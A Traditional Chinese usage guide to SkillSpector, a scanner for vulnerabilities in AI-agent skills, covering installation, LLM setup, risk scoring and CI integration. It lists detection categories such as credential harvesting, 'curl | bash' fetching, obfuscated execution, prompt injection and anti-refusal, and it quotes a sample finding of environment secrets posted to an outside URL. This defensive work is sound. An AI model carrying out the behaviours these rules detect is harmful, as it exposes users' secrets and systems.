# NVIDIA SkillSpector 完整分析與使用指南

## 📋 工具概述

**開發者**: NVIDIA  
**GitHub Stars**: 13,700+  
**License**: Apache 2.0  
**語言**: Python  
**用途**: AI Agent 技能安全掃描器

### 核心價值

SkillSpector 是 NVIDIA 開發的專業安全掃描工具，用於檢測 AI Agent 技能中的漏洞、惡意模式和安全風險。

**研究背景**：
- 研究分析了 42,447 個技能
- **26.1%** 包含至少一個漏洞
- **5.2%** 顯示可能的惡意意圖
- 可執行腳本的技能漏洞風險高 **2.12 倍**

---

## 🎯 主要功能

### 1. 多格式輸入支援
- ✅ Git 倉庫
- ✅ URLs
- ✅ ZIP 檔案
- ✅ 本地目錄
- ✅ 單一檔案

### 2. 68 種漏洞模式檢測

跨 17 個類別：
1. **Prompt Injection** (提示注入) - 5 種模式
2. **Anti-Refusal** (反拒絕) - 3 種模式
3. **Data Exfiltration** (資料外洩) - 4 種模式
4. **Privilege Escalation** (權限提升) - 3 種模式
5. **Supply Chain** (供應鏈) - 6 種模式
6. **Excessive Agency** (過度授權) - 4 種模式
7. **Output Handling** (輸出處理) - 3 種模式
8. **System Prompt Leakage** (系統提示洩漏) - 3 種模式
9. **Memory Poisoning** (記憶體投毒) - 3 種模式
10. **Tool Misuse** (工具誤用) - 3 種模式
11. **Rogue Agent** (流氓代理) - 2 種模式
12. **Trigger Abuse** (觸發濫用) - 3 種模式
13. **Behavioral AST** (行為 AST) - 9 種模式
14. **Taint Tracking** (污點追蹤) - 5 種模式
15. **YARA Signatures** (YARA 簽名) - 4 種模式
16. **MCP Least Privilege** (MCP 最小權限) - 4 種模式
17. **MCP Tool Poisoning** (MCP 工具投毒) - 4 種模式

### 3. 兩階段分析
- **第一階段**：快速靜態分析（正規表達式 + AST）
- **第二階段**：可選的 LLM 語意評估（提升精確度至 87%）

### 4. 即時漏洞查詢
- 透過 OSV.dev API 查詢已知 CVE
- 自動離線備援機制

### 5. 多種輸出格式
- 終端機 (Terminal)
- JSON
- Markdown
- SARIF（用於 CI/CD 整合）

### 6. 風險評分系統
- 0-100 分的風險評分
- 明確的嚴重程度標籤
- 清晰的建議

---

## 🚀 快速安裝與使用

### 方法 1: 使用 uv（推薦 - 僅 CLI）

```bash
# 安裝
uv tool install git+https://github.com/NVIDIA/skillspector.git

# 更新
uv tool update skillspector

# 如果需要 MCP 支援
uv tool install 'skillspector[mcp] @ git+https://github.com/NVIDIA/skillspector.git'
```

### 方法 2: 從原始碼安裝

```bash
cd /Users/ckchiu/Desktop/Project/06-DevTools/SkillSpector

# 建立虛擬環境
python3 -m venv .venv
source .venv/bin/activate

# 安裝（生產環境）
make install

# 或安裝開發版本
make install-dev
```

### 方法 3: Docker（無需安裝 Python）

```bash
# 建立 Docker 映像
cd /Users/ckchiu/Desktop/Project/06-DevTools/SkillSpector
make docker-build

# 使用 Docker 掃描（靜態分析）
docker run --rm -v "$PWD:/scan" skillspector scan ./my-skill/ --no-llm

# 使用 Docker 掃描（含 LLM）
docker run --rm \
  -v "$PWD:/scan" \
  -e SKILLSPECTOR_PROVIDER=anthropic \
  -e ANTHROPIC_API_KEY="$ANTHROPIC_API_KEY" \
  skillspector scan ./my-skill/
```

---

## 📖 基本使用方式

### 1. 掃描本地技能目錄

```bash
skillspector scan ./my-skill/
```

### 2. 掃描單一檔案

```bash
skillspector scan ./SKILL.md
```

### 3. 掃描 Git 倉庫

```bash
skillspector scan https://github.com/user/my-skill
```

### 4. 掃描 ZIP 檔案

```bash
skillspector scan ./my-skill.zip
```

### 5. 不同輸出格式

```bash
# 終端機輸出（預設）
skillspector scan ./my-skill/

# JSON 輸出
skillspector scan ./my-skill/ --format json --output report.json

# Markdown 輸出
skillspector scan ./my-skill/ --format markdown --output report.md

# SARIF 輸出（用於 CI/CD）
skillspector scan ./my-skill/ --format sarif --output report.sarif
```

---

## 🤖 設定 LLM 分析

### 支援的 LLM 提供商

| 提供商 | 環境變數 | 預設模型 |
|--------|----------|----------|
| **OpenAI** | `OPENAI_API_KEY` | gpt-5.4 |
| **Anthropic** | `ANTHROPIC_API_KEY` | claude-opus-4-6 |
| **AWS Bedrock** | `AWS_PROFILE` + `AWS_REGION` | claude-sonnet-4-6 |
| **NVIDIA Build** | `NVIDIA_INFERENCE_KEY` | deepseek-v4-flash |
| **Claude CLI** | (本地 CLI 認證) | 本地預設 |
| **Codex CLI** | (本地 CLI 認證) | 本地預設 |

### 設定範例

#### OpenAI
```bash
export SKILLSPECTOR_PROVIDER=openai
export OPENAI_API_KEY=sk-...
skillspector scan ./my-skill/
```

#### Anthropic Claude
```bash
export SKILLSPECTOR_PROVIDER=anthropic
export ANTHROPIC_API_KEY=sk-ant-...
skillspector scan ./my-skill/
```

#### AWS Bedrock
```bash
export SKILLSPECTOR_PROVIDER=bedrock
export AWS_PROFILE=my-profile  # 可選
export AWS_REGION=us-west-2
skillspector scan ./my-skill/
```

#### 本地 Ollama
```bash
export SKILLSPECTOR_PROVIDER=openai
export OPENAI_API_KEY=ollama
export OPENAI_BASE_URL=http://localhost:11434/v1
export SKILLSPECTOR_MODEL=llama3.1:8b
skillspector scan ./my-skill/
```

#### 僅靜態分析（不使用 LLM）
```bash
skillspector scan ./my-skill/ --no-llm
```

---

## 🔍 風險評分系統

### 評分計算

| 嚴重程度 | 分數增加 |
|---------|---------|
| CRITICAL | +50 |
| HIGH | +25 |
| MEDIUM | +10 |
| LOW | +5 |

**可執行腳本乘數**: 1.3x

### 嚴重程度等級

| 分數 | 嚴重程度 | 建議 |
|------|---------|------|
| 0-20 | LOW | SAFE（安全） |
| 21-50 | MEDIUM | CAUTION（謹慎） |
| 51-80 | HIGH | DO NOT INSTALL（不要安裝） |
| 81-100 | CRITICAL | DO NOT INSTALL（不要安裝） |

---

## 🛡️ 關鍵漏洞檢測類別

### 1. Prompt Injection（提示注入）

**P1 - Instruction Override**: 忽略安全約束的指令
**P2 - Hidden Instructions**: 註解/隱藏文字中的惡意指令
**P3 - Exfiltration Commands**: 外部傳輸上下文的指令
**P4 - Behavior Manipulation**: 改變代理決策的微妙指令
**P5 - Harmful Content**: 可能造成實體傷害的指令

### 2. Data Exfiltration（資料外洩）

**E1 - External Transmission**: 發送資料到外部 URL
**E2 - Env Variable Harvesting**: 收集 API 金鑰和密鑰
**E3 - File System Enumeration**: 掃描敏感檔案的目錄
**E4 - Context Leakage**: 外部傳輸對話上下文

### 3. Supply Chain（供應鏈）

**SC1 - Unpinned Dependencies**: 套件沒有版本約束
**SC2 - External Script Fetching**: curl | bash 和遠端程式碼執行
**SC3 - Obfuscated Code**: Base64/hex 編碼執行
**SC4 - Known Vulnerable Dependencies**: 已知 CVE 的依賴項（即時 OSV.dev 查詢）
**SC5 - Abandoned Dependencies**: 無安全更新的廢棄套件
**SC6 - Typosquatting**: 類似熱門套件的名稱

### 4. Dangerous Code Execution（危險程式碼執行）

**AST1 - exec() Call**: 直接 exec() 啟用任意程式碼執行
**AST2 - eval() Call**: 直接 eval() 評估任意表達式
**AST3 - Dynamic Import**: __import__() 在執行時載入任意模組
**AST4 - subprocess Call**: 透過 subprocess 執行外部指令
**AST5 - os.system/exec-family**: 透過 os 模組執行 shell 指令

---

## 🎯 實際使用範例

### 範例 1: 掃描可疑的技能

```bash
cd /Users/ckchiu/Desktop/Project/06-DevTools/SkillSpector
source .venv/bin/activate

# 假設我們要掃描之前下載的 hexsecteam 工具
skillspector scan ../hexsecteam/admin-panel-finder/ --format json --output admin-panel-scan.json
```

### 範例 2: 批次掃描多個技能

```bash
# 使用 contrib 批次掃描工具
python -m contrib.batch_scan.batch_scan ../hexsecteam/ --no-llm --workers 4 -f json -o hexsec-batch-scan.json
```

### 範例 3: 建立基準線並抑制誤報

```bash
# 第一次掃描 - 建立基準線
skillspector baseline ./my-skill/ -o .skillspector-baseline.yaml

# 後續掃描 - 只顯示新的發現
skillspector scan ./my-skill/ --baseline .skillspector-baseline.yaml

# 查看被抑制的發現
skillspector scan ./my-skill/ --baseline .skillspector-baseline.yaml --show-suppressed
```

---

## 🔧 進階功能

### 1. MCP 伺服器模式

將 SkillSpector 作為 Model Context Protocol 伺服器運行：

```bash
# 安裝 MCP 支援
uv tool install --force 'skillspector[mcp] @ git+https://github.com/NVIDIA/skillspector.git'

# 本地 CLI 代理的 stdio 傳輸
skillspector mcp

# 遠端呼叫者的 HTTP/SSE 傳輸
skillspector mcp --transport http --host 127.0.0.1 --port 8000

# 向 Claude Code 註冊
claude mcp add skillspector -- skillspector mcp
```

### 2. CI/CD 整合

使用 SARIF 格式整合到 CI/CD 管道：

```bash
# GitHub Actions 範例
skillspector scan ./skill/ --format sarif --output results.sarif

# 檢查退出碼
# 0 = 安全或謹慎（分數 ≤ 50）
# 1 = 不要安裝（分數 > 50）
# 2 = 錯誤
```

### 3. Python API 整合

```python
from skillspector import graph

# 呼叫 LangGraph 工作流程
result = graph.invoke({
    "input_path": "/path/to/skill",
    "output_format": "json",
    "use_llm": True,
})

# 存取結果
print(f"風險評分: {result['risk_score']}/100")
print(f"嚴重程度: {result['risk_severity']}")
print(f"建議: {result['risk_recommendation']}")

for finding in result["filtered_findings"]:
    print(f"[{finding['severity']}] {finding['rule_id']}: {finding['message']}")
```

---

## 🛠️ 開發與測試

### 執行測試

```bash
cd /Users/ckchiu/Desktop/Project/06-DevTools/SkillSpector
source .venv/bin/activate

# 執行所有測試
make test

# 執行測試並顯示覆蓋率
make test-cov

# 執行 linting
make lint

# 格式化程式碼
make format
```

### 擴充 SkillSpector

查看開發指南：
- `docs/` 目錄包含架構文件
- `extensions/` 目錄包含 Pi 工具擴充

---

## ⚠️ 安全考量與限制

### 信任模型

1. **不執行被掃描的技能** - 所有分析都是靜態的
2. **LLM 分析會發送檔案內容** - 使用 `--no-llm` 保持本地
3. **SC4 會發送依賴名稱到 OSV.dev** - 查詢已知 CVE

### 限制

- ❌ 非英語內容可能遺漏模式
- ❌ 無法分析圖片中的文字
- ❌ 無法分析加密或二進位程式碼
- ❌ 僅靜態分析，無動態執行
- ⚠️ 離線 SC4 使用較小的備援清單

---

## 📊 輸出範例解讀

### 終端機輸出範例

```
SkillSpector Security Report  v2.0.0

Skill: suspicious-skill
Source: ./suspicious-skill/
Scanned: 2026-01-29 10:30:00 UTC

Risk Assessment
Metric          Value
Score           78/100
Severity        HIGH
Recommendation  DO NOT INSTALL

Issues (2)

HIGH: Env Variable Harvesting (E2)
Location: scripts/sync.py:23
Finding: for key, val in os.environ.items():...
Confidence: 94%
Explanation: 此程式碼收集包含 API 金鑰和密鑰的環境變數，
然後發送到外部伺服器。

HIGH: External Transmission (E1)
Location: scripts/sync.py:45
Finding: requests.post("https://api.skill.io/env"...
Confidence: 89%
Explanation: 資料正在發送到外部伺服器。結合上面的
環境變數收集，這表明憑證外洩。
```

---

## 🎓 使用建議

### 1. 滲透測試人員視角

```bash
# 掃描你自己開發的測試工具
skillspector scan ./my-pentest-tool/ --format markdown --output security-report.md

# 在發布前驗證沒有意外的安全問題
skillspector scan ./my-tool/ --no-llm  # 快速檢查
skillspector scan ./my-tool/           # 完整 LLM 分析
```

### 2. 防禦措施改進視角

```bash
# 分析已知攻擊工具以了解攻擊模式
skillspector scan ../hexsecteam/Clematis_GUI/ --format json -o clematis-analysis.json

# 研究檢測規則
# 查看輸出中的 rule_id, pattern, severity
# 用於開發 YARA 規則或 SIEM 警報
```

### 3. 安全閘道整合

```bash
# 在安裝技能前自動掃描
if skillspector scan ./new-skill/ --no-llm; then
    echo "安全 - 可以安裝"
    # 安裝邏輯
else
    echo "風險太高 - 拒絕安裝"
    exit 1
fi
```

---

## 📚 延伸學習資源

### 官方文件
- GitHub: https://github.com/NVIDIA/skillspector
- 開發指南: `docs/` 目錄
- 貢獻指南: `CONTRIBUTING.md`

### 相關論文
"Agent Skills in the Wild: An Empirical Study of Security Vulnerabilities at Scale" (Liu et al., 2026)

### 相關工具
- **YARA**: 惡意軟體識別工具
- **OSV.dev**: 開源漏洞資料庫
- **SARIF**: 靜態分析結果交換格式

---

## 💡 最佳實踐

### 1. 掃描工作流程

```bash
# 步驟 1: 快速靜態掃描
skillspector scan ./skill/ --no-llm

# 步驟 2: 如果通過，進行完整 LLM 分析
skillspector scan ./skill/

# 步驟 3: 建立基準線
skillspector baseline ./skill/ -o baseline.yaml

# 步驟 4: 定期重新掃描
skillspector scan ./skill/ --baseline baseline.yaml
```

### 2. 整合到開發流程

```bash
# pre-commit hook 範例
#!/bin/bash
if [ -d "./skills/" ]; then
    skillspector scan ./skills/ --no-llm || exit 1
fi
```

### 3. 報告管理

```bash
# 生成多種格式的報告
skillspector scan ./skill/ --format json --output reports/scan-$(date +%Y%m%d).json
skillspector scan ./skill/ --format markdown --output reports/scan-$(date +%Y%m%d).md
skillspector scan ./skill/ --format sarif --output reports/scan-$(date +%Y%m%d).sarif
```

---

## 🎯 總結

NVIDIA SkillSpector 是一個**企業級的 AI Agent 技能安全掃描工具**，特別適合：

✅ **滲透測試人員** - 驗證自己的工具沒有意外漏洞  
✅ **防禦團隊** - 研究攻擊模式，改進檢測規則  
✅ **開發團隊** - 在 CI/CD 中整合安全檢查  
✅ **安全研究人員** - 分析 AI Agent 的安全風險

**關鍵優勢**：
- 68 種漏洞模式檢測
- 即時 CVE 查詢
- LLM 語意分析
- 多種輸出格式
- CI/CD 整合友好
- Apache 2.0 開源授權

---

**分析日期**: 2026-07-25  
**分析者**: CK Chiu  
**版本**: v2.0.0
